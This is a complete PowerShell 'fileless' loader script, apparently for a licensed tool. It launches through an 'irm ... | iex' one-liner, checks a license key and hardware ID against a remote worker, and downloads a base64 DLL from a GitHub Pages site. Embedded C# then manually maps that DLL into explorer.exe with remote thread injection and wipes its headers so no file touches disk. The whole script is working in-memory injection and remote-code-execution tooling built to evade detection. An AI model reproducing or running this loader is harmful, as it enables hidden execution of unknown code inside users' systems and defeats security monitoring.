# One-line loader:  irm https://lioeakoala-beep.github.io/web/fileless/run.ps1 | iex
# No EXE on disk. The payload DLL exists only as base64 in memory and is
# manually mapped into explorer.exe. This PowerShell process exits when done.
param([string]$Key = $env:ASTA_KEY)

$ErrorActionPreference = 'Stop'

# Stamped by build_fileless_web.ps1 - change these for your own GitHub Pages site.
$BaseUrl = 'https://lioeakoala-beep.github.io/web/fileless'
$Worker  = 'https://asta-licensing.nestaware.workers.dev'
$PubHex  = 'eddad650282a1c5abed7e1fc73a772fc73048c3d660a021cb3dfc3bf72ede6218460e7c31dd2f34355b4d4355abfe80eceec2e601fce010458719c3ad073faa3'

function Stop-Loader([string]$Message) {
    Write-Host "[fileless] $Message" -ForegroundColor Red
    Start-Sleep -Seconds 4
    exit 1
}

# Enable TLS 1.2 (and TLS 1.3 where supported) for stock Windows 10 PowerShell 5.1.
$proto = [Net.SecurityProtocolType]::Tls12
if ([Enum]::GetNames([Net.SecurityProtocolType]) -contains 'Tls13') {
    $proto = $proto -bor [Net.SecurityProtocolType]::Tls13
}
[Net.ServicePointManager]::SecurityProtocol = $proto

# Host process explorer.exe is 64-bit; re-launch cleanly if started from x86 PowerShell.
if (-not [Environment]::Is64BitProcess) {
    $ps64 = Join-Path $env:WINDIR 'SysNative\WindowsPowerShell\v1.0\powershell.exe'
    if (Test-Path $ps64) {
        if (-not [string]::IsNullOrWhiteSpace($Key)) { $env:ASTA_KEY = $Key }
        & $ps64 -NoProfile -ExecutionPolicy Bypass -Command "irm '$BaseUrl/run.ps1' | iex"
        exit $LASTEXITCODE
    }
    Stop-Loader "64-bit Windows PowerShell is required. Re-run in normal Windows PowerShell (not x86)."
}

function Test-ValidHwid([string]$Value) {
    if ([string]::IsNullOrWhiteSpace($Value)) { return $false }
    $v = $Value.Trim()
    if ($v.Length -lt 8) { return $false }
    if ($v -match '^(0+[-]?)+$' -or $v -match '^(F+[-]?)+$') { return $false }
    if ($v -eq '03000200-0400-0500-0006-000700080009') { return $false }
    if ($v -match '^(not specified|to be filled|default string|system serial|none|unknown|n/a|o\.?e\.?m\.?)$') {
        return $false
    }
    return $true
}

# ---------------------------------------------------------------------------
# 1. Key check - worker returns an ECDSA-P256 signed verdict.
# ---------------------------------------------------------------------------
$Key = ([string]$Key).Trim().Trim('"', "'").ToUpperInvariant()
if ([string]::IsNullOrWhiteSpace($Key) -or $Key -match '^YOUR_?KEY' -or $Key -match 'XXXX') {
    $Key = ([string](Read-Host 'License key')).Trim().Trim('"', "'").ToUpperInvariant()
}
if ([string]::IsNullOrWhiteSpace($Key) -or $Key -match '^YOUR_?KEY' -or $Key -match 'XXXX') {
    Stop-Loader 'No valid license key supplied.'
}

$hwid = $null
try {
    $cand = [string](Get-CimInstance Win32_ComputerSystemProduct -ErrorAction Stop).UUID
    if (Test-ValidHwid $cand) { $hwid = $cand.Trim() }
} catch {}
if (-not $hwid) {
    try {
        $cand = [string](Get-CimInstance Win32_BaseBoard -ErrorAction Stop).SerialNumber
        if (Test-ValidHwid $cand) { $hwid = $cand.Trim() }
    } catch {}
}
if (-not $hwid) {
    try {
        $cand = [string](Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name 'MachineGuid' -ErrorAction Stop).MachineGuid
        if (Test-ValidHwid $cand) { $hwid = $cand.Trim() }
    } catch {}
}
if ([string]::IsNullOrWhiteSpace($hwid)) { $hwid = 'unknown' }

$body = @{ key = $Key; hwid = $hwid } | ConvertTo-Json -Compress
try {
    $reply = Invoke-RestMethod -Method Post -Uri "$Worker/validate" `
        -Body $body -ContentType 'application/json' -TimeoutSec 20 -ErrorAction Stop
} catch {
    Stop-Loader "Key check failed: $($_.Exception.Message)"
}
if (-not $reply.payload -or -not $reply.sig) { Stop-Loader 'Malformed key response.' }

$ec = $null
try {
    $b64 = $reply.sig -replace '-', '+' -replace '_', '/'
    $sigRaw = [Convert]::FromBase64String($b64.PadRight(($b64.Length + 3) -band -4, '='))
    # WebCrypto emits raw P-256 r||s; .NET ECDsa.VerifyData accepts it as-is.
    $curve = [Security.Cryptography.ECCurve+NamedCurves]::nistP256
    if (-not $curve.IsNamed) {
        $curve = [Security.Cryptography.ECCurve]::CreateFromFriendlyName('nistP256')
    }
    $ec = [Security.Cryptography.ECDsa]::Create($curve)
    $qx = [byte[]]::new(32)
    $qy = [byte[]]::new(32)
    for ($i = 0; $i -lt 32; $i++) {
        $qx[$i] = [Convert]::ToByte($PubHex.Substring($i * 2, 2), 16)
        $qy[$i] = [Convert]::ToByte($PubHex.Substring(($i + 32) * 2, 2), 16)
    }
    $q = New-Object System.Security.Cryptography.ECPoint
    $q.X = $qx
    $q.Y = $qy
    $ec.ImportParameters([Security.Cryptography.ECParameters]@{
        Curve = $curve
        Q = $q
    })
    $signed = [Text.Encoding]::UTF8.GetBytes([string]$reply.payload)
    if (-not $ec.VerifyData($signed, $sigRaw, [Security.Cryptography.HashAlgorithmName]::SHA256)) {
        Stop-Loader 'Key signature rejected.'
    }
    $verdict = [string]$reply.payload | ConvertFrom-Json
    if (-not $verdict.ok) {
        if ($verdict.reason -eq 'hwid_mismatch') {
            Stop-Loader 'Key denied: already bound to another PC (hwid_mismatch). Use your own key or reset HWID.'
        }
        Stop-Loader "Key denied: $($verdict.reason)"
    }
    if ($verdict.expiresUtc -ne $null -and [string]$verdict.expiresUtc -ne '0') {
        $rawExp = [string]$verdict.expiresUtc
        if ($rawExp -match '^\d+$') {
            $exp = [DateTimeOffset]::FromUnixTimeSeconds([long]$rawExp).UtcDateTime
        } else {
            $exp = [DateTime]::Parse($rawExp).ToUniversalTime()
        }
        if ($exp -lt [DateTime]::UtcNow) { Stop-Loader 'Key expired.' }
    }
    Write-Host "[fileless] key accepted ($($verdict.role))" -ForegroundColor Green
} catch {
    Stop-Loader "Key verification error: $($_.Exception.Message)"
} finally {
    if ($ec) { $ec.Dispose() }
}

# ---------------------------------------------------------------------------
# 2. Payload - base64 text from the same static site, never written to disk.
# ---------------------------------------------------------------------------
try {
    $resp = Invoke-WebRequest -Uri "$BaseUrl/payload.b64" -UseBasicParsing -TimeoutSec 60 -ErrorAction Stop
    $raw = $resp.Content
    # PowerShell 5.1 hands back a byte[] for unknown MIME types like .b64.
    if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
    $pe = [Convert]::FromBase64String(($raw -replace '\s', ''))
    if ($pe.Length -lt 2048) { throw 'payload too small' }
    Write-Host "[fileless] payload in memory: $($pe.Length) bytes" -ForegroundColor Cyan
} catch {
    Stop-Loader "Payload fetch failed: $($_.Exception.Message)"
}

# ---------------------------------------------------------------------------
# 3. In-memory manual map into explorer.exe (with signed grant handoff), exit PS.
# ---------------------------------------------------------------------------
if (-not ('GhostMapV2' -as [type])) {
Add-Type -TypeDefinition @"
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;

public static class GhostMapV2
{
    [DllImport("kernel32.dll", CharSet=CharSet.Ansi, SetLastError=true)]
    static extern IntPtr LoadLibraryA(string name);
    [DllImport("kernel32.dll", CharSet=CharSet.Ansi, SetLastError=true)]
    static extern IntPtr GetProcAddress(IntPtr h, string name);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr VirtualAllocEx(IntPtr p, IntPtr addr, UIntPtr size, uint alloc, uint prot);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool VirtualFreeEx(IntPtr p, IntPtr addr, UIntPtr size, uint freeType);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool WriteProcessMemory(IntPtr p, IntPtr addr, byte[] buf, UIntPtr size, out UIntPtr written);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool VirtualProtectEx(IntPtr p, IntPtr addr, UIntPtr size, uint prot, out uint old);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool FlushInstructionCache(IntPtr p, IntPtr addr, UIntPtr size);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr sa, UIntPtr stack, IntPtr start, IntPtr param, uint flags, out IntPtr tid);
    [DllImport("psapi.dll", SetLastError=true)]
    static extern bool EnumProcessModulesEx(IntPtr p, IntPtr[] mods, uint cb, out uint needed, uint filter);
    [DllImport("psapi.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    static extern uint GetModuleFileNameExW(IntPtr p, IntPtr mod, System.Text.StringBuilder name, uint size);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    static extern bool GetModuleHandleExW(uint flags, IntPtr address, out IntPtr module);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)]
    static extern uint GetModuleFileNameW(IntPtr module, System.Text.StringBuilder name, uint size);

    static ushort U16(byte[] b, int o) { return BitConverter.ToUInt16(b, o); }
    static uint U32(byte[] b, int o) { return BitConverter.ToUInt32(b, o); }
    static ulong U64(byte[] b, int o) { return BitConverter.ToUInt64(b, o); }

    static void W32(byte[] b, int o, uint v) { Buffer.BlockCopy(BitConverter.GetBytes(v), 0, b, o, 4); }
    static void W64(byte[] b, int o, ulong v) { Buffer.BlockCopy(BitConverter.GetBytes(v), 0, b, o, 8); }

    public static string Map(byte[] pe, string procName, byte[] payloadUtf8, byte[] sigAscii)
    {
        int e_lfanew = (int)U32(pe, 0x3c);
        if (U16(pe, e_lfanew) != 0x4550) throw new Exception("not a PE image");
        int coff = e_lfanew + 4;
        ushort sections = U16(pe, coff + 2);
        ushort optSize = U16(pe, coff + 16);
        int opt = coff + 20;
        if (U16(pe, opt) != 0x20b) throw new Exception("x64 image required");
        ulong imageBase = U64(pe, opt + 24);
        uint sizeOfImage = U32(pe, opt + 56);
        uint sizeOfHeaders = U32(pe, opt + 60);
        uint entryRva = U32(pe, opt + 16);

        byte[] image = new byte[sizeOfImage];
        Buffer.BlockCopy(pe, 0, image, 0, (int)Math.Min(sizeOfHeaders, (uint)pe.Length));

        int secTab = opt + optSize;
        for (int i = 0; i < sections; i++)
        {
            int s = secTab + i * 40;
            uint vsize = U32(pe, s + 8);
            uint va = U32(pe, s + 12);
            uint rawSize = U32(pe, s + 16);
            uint rawPtr = U32(pe, s + 20);
            uint copy = Math.Min(rawSize, vsize);
            if (rawPtr + copy > (uint)pe.Length || va + copy > sizeOfImage) continue;
            Buffer.BlockCopy(pe, (int)rawPtr, image, (int)va, (int)copy);
        }

        int mySession = Process.GetCurrentProcess().SessionId;
        Process[] procs = Process.GetProcessesByName(procName);
        if (procs.Length == 0) throw new Exception(procName + " is not running");
        Process targetProc = null;
        foreach (Process cand in procs)
        {
            if (cand.SessionId != mySession) continue;
            if (targetProc == null || (cand.MainWindowHandle != IntPtr.Zero && targetProc.MainWindowHandle == IntPtr.Zero))
                targetProc = cand;
        }
        if (targetProc == null) targetProc = procs[0];
        int pid = targetProc.Id;

        // CREATE_THREAD(0x2)|VM_OPERATION(0x8)|VM_READ(0x10)|VM_WRITE(0x20)|QUERY(0x400)
        IntPtr h = OpenProcess(0x043A, false, pid);
        if (h == IntPtr.Zero) throw new Exception("OpenProcess failed: " + Marshal.GetLastWin32Error());

        try
        {
            var remoteBases = new System.Collections.Generic.Dictionary<string, ulong>(StringComparer.OrdinalIgnoreCase);
            Action refreshModules = () => {
                remoteBases.Clear();
                uint need = 0;
                EnumProcessModulesEx(h, null, 0, out need, 0x03);
                if (need == 0) return;
                var mods = new IntPtr[need / (uint)IntPtr.Size];
                uint got = 0;
                if (!EnumProcessModulesEx(h, mods, (uint)(mods.Length * IntPtr.Size), out got, 0x03)) return;
                for (int k = 0; k < mods.Length && k < (int)(got / (uint)IntPtr.Size); k++) {
                    var sb = new System.Text.StringBuilder(260);
                    GetModuleFileNameExW(h, mods[k], sb, 260);
                    string file = System.IO.Path.GetFileName(sb.ToString());
                    if (!string.IsNullOrEmpty(file) && !remoteBases.ContainsKey(file))
                        remoteBases[file] = (ulong)mods[k].ToInt64();
                }
            };
            refreshModules();

            Func<string, ulong> ensureModule = (dll) => {
                string file = System.IO.Path.GetFileName(dll);
                ulong rb = 0;
                if (remoteBases.TryGetValue(file, out rb)) return rb;
                ulong k32 = 0;
                if (!remoteBases.TryGetValue("KERNEL32.dll", out k32) &&
                    !remoteBases.TryGetValue("kernel32.dll", out k32)) return 0;
                IntPtr k32local = LoadLibraryA("kernel32.dll");
                ulong llRva = (ulong)GetProcAddress(k32local, "LoadLibraryA").ToInt64() - (ulong)k32local.ToInt64();
                byte[] path = System.Text.Encoding.ASCII.GetBytes(dll + "\0");
                IntPtr ppath = VirtualAllocEx(h, IntPtr.Zero, (UIntPtr)path.Length, 0x1000, 0x04);
                if (ppath == IntPtr.Zero) return 0;
                try {
                    UIntPtr w;
                    if (!WriteProcessMemory(h, ppath, path, (UIntPtr)path.Length, out w)) return 0;
                    IntPtr tid2;
                    IntPtr th = CreateRemoteThread(h, IntPtr.Zero, UIntPtr.Zero,
                        new IntPtr((long)(k32 + llRva)), ppath, 0, out tid2);
                    if (th == IntPtr.Zero) return 0;
                    WaitForSingleObject(th, 5000);
                    CloseHandle(th);
                    refreshModules();
                    remoteBases.TryGetValue(file, out rb);
                    return rb;
                } finally {
                    VirtualFreeEx(h, ppath, UIntPtr.Zero, 0x8000);
                }
            };

            // Imports (directory 1).
            uint importRva = U32(pe, opt + 112 + 1 * 8);
            if (importRva != 0)
            {
                int d = (int)importRva;
                while (d + 20 <= image.Length)
                {
                    uint oft = U32(image, d), nameRva = U32(image, d + 12), ft = U32(image, d + 16);
                    if (oft == 0 && nameRva == 0 && ft == 0) break;
                    if (nameRva == 0 || nameRva >= (uint)image.Length) break;
                    int ns = (int)nameRva;
                    while (ns < image.Length && image[ns] != 0) ns++;
                    string dll = System.Text.Encoding.ASCII.GetString(image, (int)nameRva, ns - (int)nameRva);
                    IntPtr mod = LoadLibraryA(dll);
                    if (mod == IntPtr.Zero) throw new Exception("LoadLibrary failed: " + dll);
                    string dllFile = System.IO.Path.GetFileName(dll);
                    bool isCrtApiSet = dllFile.StartsWith("api-ms-win-crt-", StringComparison.OrdinalIgnoreCase);
                    IntPtr realMod = mod;
                    string remoteName = dll;
                    if (isCrtApiSet) {
                        realMod = LoadLibraryA("ucrtbase.dll");
                        if (realMod == IntPtr.Zero) throw new Exception("ucrtbase.dll unavailable");
                        remoteName = "C:\\Windows\\System32\\ucrtbase.dll";
                    }
                    ulong localBase = (ulong)realMod.ToInt64();
                    ulong remoteBase = ensureModule(remoteName);
                    if (remoteBase == 0) remoteBase = localBase;
                    int thunk = (int)(oft != 0 ? oft : ft);
                    int write = (int)ft;
                    while (thunk + 8 <= image.Length)
                    {
                        ulong v = U64(image, thunk);
                        if (v == 0) break;
                        IntPtr addr;
                        if ((v & 0x8000000000000000UL) != 0)
                        {
                            addr = GetProcAddress(mod, "#" + (v & 0xffff).ToString());
                        }
                        else
                        {
                            int nb = (int)v + 2;
                            while (nb < image.Length && image[nb] != 0) nb++;
                            string fn = System.Text.Encoding.ASCII.GetString(image, (int)v + 2, nb - ((int)v + 2));
                            addr = GetProcAddress(mod, fn);
                        }
                        if (addr == IntPtr.Zero) throw new Exception("GetProcAddress failed in " + dll);
                        IntPtr owner = IntPtr.Zero;
                        ulong ownerLocal = localBase, ownerRemote = remoteBase;
                        if (GetModuleHandleExW(0x00000004, addr, out owner) && owner != IntPtr.Zero) {
                            var ob = new System.Text.StringBuilder(260);
                            GetModuleFileNameW(owner, ob, 260);
                            ownerLocal = (ulong)owner.ToInt64();
                            ulong rb2 = ensureModule(ob.ToString());
                            if (rb2 != 0) ownerRemote = rb2;
                        }
                        ulong fnRva = (ulong)addr.ToInt64() - ownerLocal;
                        W64(image, write, ownerRemote + fnRva);
                        thunk += 8; write += 8;
                    }
                    d += 20;
                }
            }

            IntPtr remote = VirtualAllocEx(h, IntPtr.Zero, (UIntPtr)sizeOfImage, 0x1000, 0x04);
            if (remote == IntPtr.Zero) throw new Exception("VirtualAllocEx failed");
            ulong newBase = (ulong)remote.ToInt64();
            ulong delta = newBase - imageBase;

            // Base relocations (directory 5).
            uint relocRva = U32(pe, opt + 112 + 5 * 8);
            uint relocSize = U32(pe, opt + 112 + 5 * 8 + 4);
            if (relocRva != 0 && relocSize != 0)
            {
                int p = (int)relocRva, end = (int)(relocRva + relocSize);
                while (p + 8 <= end)
                {
                    uint page = U32(image, p);
                    uint block = U32(image, p + 4);
                    if (block < 10 || p + block > end) break;
                    int q = p + 8;
                    while (q + 2 <= p + (int)block)
                    {
                        ushort e = U16(image, q);
                        int type = e >> 12, off = e & 0xfff;
                        int target = (int)(page + (uint)off);
                        if (type == 10 && target + 8 <= image.Length)
                            W64(image, target, U64(image, target) + delta);
                        else if (type == 3 && target + 4 <= image.Length)
                            W32(image, target, U32(image, target) + (uint)delta);
                        else if (type != 0) throw new Exception("unknown reloc type " + type);
                        q += 2;
                    }
                    p += (int)block;
                }
            }

            UIntPtr written;
            if (!WriteProcessMemory(h, remote, image, (UIntPtr)image.Length, out written))
                throw new Exception("image WriteProcessMemory failed: " + Marshal.GetLastWin32Error());

            uint wipe = Math.Min(sizeOfHeaders, 0x1000u);
            byte[] zeros = new byte[wipe];
            if (!WriteProcessMemory(h, remote, zeros, (UIntPtr)wipe, out written))
                throw new Exception("header wipe failed: " + Marshal.GetLastWin32Error());

            for (int i = 0; i < sections; i++)
            {
                int s = secTab + i * 40;
                uint va = U32(pe, s + 12), vsize = U32(pe, s + 8), chars = U32(pe, s + 36);
                uint prot;
                if ((chars & 0x20000000u) != 0) prot = (chars & 0x80000000u) != 0 ? 0x40u : 0x20u; // EXECUTE_RW / EXECUTE_READ
                else prot = (chars & 0x80000000u) != 0 ? 0x04u : 0x02u;                            // RW / RO
                uint old;
                IntPtr addr = new IntPtr(remote.ToInt64() + va);
                VirtualProtectEx(h, addr, (UIntPtr)vsize, prot, out old);
            }
            FlushInstructionCache(h, remote, (UIntPtr)image.Length);

            // Pack FilelessGrantHandoff (40 bytes) + payload + sig for DllMain lpReserved.
            int payloadOff = 40;
            int sigOff = payloadOff + payloadUtf8.Length + 1;
            int handoffSize = sigOff + sigAscii.Length + 1;
            IntPtr handoffPtr = VirtualAllocEx(h, IntPtr.Zero, (UIntPtr)handoffSize, 0x1000, 0x04);
            if (handoffPtr == IntPtr.Zero) throw new Exception("handoff allocation failed: " + Marshal.GetLastWin32Error());
            ulong handoffBase = (ulong)handoffPtr.ToInt64();
            byte[] handoffBuf = new byte[handoffSize];
            W64(handoffBuf, 0, 0x4153544147524E54UL); // "ASTAGRNT"
            W32(handoffBuf, 8, 1u);
            W32(handoffBuf, 12, (uint)payloadUtf8.Length);
            W64(handoffBuf, 16, handoffBase + (ulong)payloadOff);
            W32(handoffBuf, 24, (uint)sigAscii.Length);
            W32(handoffBuf, 28, 0u);
            W64(handoffBuf, 32, handoffBase + (ulong)sigOff);
            Buffer.BlockCopy(payloadUtf8, 0, handoffBuf, payloadOff, payloadUtf8.Length);
            Buffer.BlockCopy(sigAscii, 0, handoffBuf, sigOff, sigAscii.Length);
            if (!WriteProcessMemory(h, handoffPtr, handoffBuf, (UIntPtr)handoffBuf.Length, out written))
                throw new Exception("handoff WriteProcessMemory failed: " + Marshal.GetLastWin32Error());
            uint oldHandoffProt;
            VirtualProtectEx(h, handoffPtr, (UIntPtr)handoffBuf.Length, 0x02u, out oldHandoffProt);

            var code = new System.Collections.Generic.List<byte>();
            code.Add(0x48); code.Add(0x83); code.Add(0xE4); code.Add(0xF0); // and rsp, -16
            code.Add(0x48); code.Add(0x83); code.Add(0xEC); code.Add(0x20); // sub rsp, 0x20
            Action<ulong, ulong, uint, ulong> emitCall = (fn, a, b, c) => {
                code.Add(0x48); code.Add(0xB8); // mov rax, fn
                code.AddRange(BitConverter.GetBytes(fn));
                code.Add(0x48); code.Add(0xB9); // mov rcx, a
                code.AddRange(BitConverter.GetBytes(a));
                code.Add(0xBA);                 // mov edx, b
                code.AddRange(BitConverter.GetBytes(b));
                code.Add(0x49); code.Add(0xB8); // mov r8, c
                code.AddRange(BitConverter.GetBytes(c));
                code.Add(0xFF); code.Add(0xD0); // call rax
            };

            uint excRva = U32(pe, opt + 112 + 3 * 8);
            uint excSize = U32(pe, opt + 112 + 3 * 8 + 4);
            if (excRva != 0 && excSize >= 12) {
                IntPtr ntdllLocal = LoadLibraryA("ntdll.dll");
                IntPtr rtl = GetProcAddress(ntdllLocal, "RtlAddFunctionTable");
                ulong ntdllRemote = ensureModule("C:\\Windows\\System32\\ntdll.dll");
                if (rtl != IntPtr.Zero && ntdllLocal != IntPtr.Zero) {
                    ulong rtlRva = (ulong)rtl.ToInt64() - (ulong)ntdllLocal.ToInt64();
                    ulong rtlTarget = (ntdllRemote != 0 ? ntdllRemote : (ulong)ntdllLocal.ToInt64()) + rtlRva;
                    emitCall(rtlTarget, newBase + excRva, excSize / 12, newBase);
                }
            }

            uint tlsRva = U32(pe, opt + 112 + 9 * 8);
            if (tlsRva != 0 && tlsRva + 40u <= (uint)image.Length) {
                ulong callbacksVa = U64(image, (int)tlsRva + 24);
                if (callbacksVa > newBase && callbacksVa - newBase + 8 <= (ulong)image.Length) {
                    ulong cbRva = callbacksVa - newBase;
                    int guard = 0;
                    while (cbRva + 8 <= (ulong)image.Length && guard++ < 64) {
                        ulong fnRemote = U64(image, (int)cbRva);
                        if (fnRemote == 0) break;
                        emitCall(fnRemote, newBase, 1, 0);
                        cbRva += 8;
                    }
                }
            }

            emitCall(newBase + entryRva, newBase, 1, handoffBase);
            IntPtr k32exit = LoadLibraryA("kernel32.dll");
            ulong etRva = (ulong)GetProcAddress(k32exit, "ExitThread").ToInt64() - (ulong)k32exit.ToInt64();
            ulong etRemote = 0;
            if (!remoteBases.TryGetValue("KERNEL32.dll", out etRemote) && !remoteBases.TryGetValue("kernel32.dll", out etRemote))
                etRemote = (ulong)k32exit.ToInt64();
            emitCall(etRemote + etRva, 0, 0, 0);

            byte[] stub = code.ToArray();
            IntPtr stubAddr = VirtualAllocEx(h, IntPtr.Zero, (UIntPtr)(stub.Length + 16), 0x1000, 0x40);
            if (stubAddr == IntPtr.Zero) throw new Exception("stub allocation failed: " + Marshal.GetLastWin32Error());
            if (!WriteProcessMemory(h, stubAddr, stub, (UIntPtr)stub.Length, out written))
                throw new Exception("stub WriteProcessMemory failed: " + Marshal.GetLastWin32Error());

            IntPtr tid;
            IntPtr thread = CreateRemoteThread(h, IntPtr.Zero, UIntPtr.Zero, stubAddr, IntPtr.Zero, 0, out tid);
            if (thread == IntPtr.Zero) throw new Exception("CreateRemoteThread failed: " + Marshal.GetLastWin32Error());
            if (WaitForSingleObject(thread, 3000) == 0) {
                VirtualFreeEx(h, stubAddr, UIntPtr.Zero, 0x8000);
                VirtualFreeEx(h, handoffPtr, UIntPtr.Zero, 0x8000);
            }
            CloseHandle(thread);
            return "mapped into " + procName + " pid " + pid + " at 0x" + newBase.ToString("X16");
        }
        finally
        {
            CloseHandle(h);
        }
    }
}
"@ -Language CSharp
}

try {
    $payloadBytes = [Text.Encoding]::UTF8.GetBytes([string]$reply.payload)
    $sigBytes = [Text.Encoding]::ASCII.GetBytes([string]$reply.sig)
    $result = [GhostMapV2]::Map($pe, 'explorer', $payloadBytes, $sigBytes)
    Write-Host "[fileless] $result" -ForegroundColor Green
} catch {
    Stop-Loader "Map failed: $($_.Exception.Message)"
}

# Payload is resident in explorer; PowerShell's job is finished.
exit 0
